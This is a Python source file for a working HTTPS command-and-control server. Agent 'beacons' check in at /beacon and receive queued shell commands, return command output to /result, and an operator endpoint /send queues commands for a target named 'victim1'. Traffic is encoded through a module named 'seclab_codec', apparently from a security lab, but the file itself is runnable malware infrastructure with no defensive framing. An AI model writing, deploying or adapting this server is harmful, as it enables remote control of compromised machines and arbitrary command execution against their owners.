import ssl, sys, json
from http.server import BaseHTTPRequestHandler, HTTPServer
sys.path.insert(0, ".")
from seclab_codec import SecLabHTTPSCodec

codec       = SecLabHTTPSCodec()
pending_cmd = {}
cmd_result  = {}

class Handler(BaseHTTPRequestHandler):
    def _read_body(self):
        length = int(self.headers.get("Content-Length", 0))
        return self.rfile.read(length)

    def do_POST(self):
        raw = self._read_body()
        if self.path == "/beacon":
            agent = codec.decode(raw).decode("utf-8").strip()
            print(f"[+] Beacon from: {agent}")
            cmd = pending_cmd.pop(agent, "noop")
            out = codec.encode(cmd.encode("utf-8"))
            self._send(200, out)
        elif self.path == "/result":
            text  = codec.decode(raw).decode("utf-8")
            parts = text.split("|", 1)
            agent = parts[0]
            output = parts[1] if len(parts) > 1 else ""
            cmd_result[agent] = output
            print(f"[<] {agent}: {output[:120]}")
            self._send(200, codec.encode(b"ack"))
        elif self.path == "/send":
            data  = json.loads(raw.decode("utf-8"))
            agent = data.get("agent", "victim1")
            cmd   = data.get("cmd", "whoami")
            pending_cmd[agent] = cmd
            print(f"[>] Queued for {agent}: {cmd}")
            self._send(200, json.dumps({"queued": cmd}).encode())
        else:
            self._send(404, b"not found")

    def do_GET(self):
        if self.path.startswith("/read"):
            agent = "victim1"
            result = cmd_result.get(agent, "(no result yet)")
            self._send(200, json.dumps({"result": result}).encode())
        else:
            self._send(404, b"not found")

    def _send(self, code, body):
        self.send_response(code)
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        self.wfile.write(body)

    def log_message(self, fmt, *args):
        pass

if __name__ == "__main__":
    httpd = HTTPServer(("0.0.0.0", 443), Handler)
    ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
    ctx.load_cert_chain("certificates/server.crt", "certificates/server.key")
    httpd.socket = ctx.wrap_socket(httpd.socket, server_side=True)
    print("[*] HTTPS C2 server listening on 0.0.0.0:443")
    httpd.serve_forever()
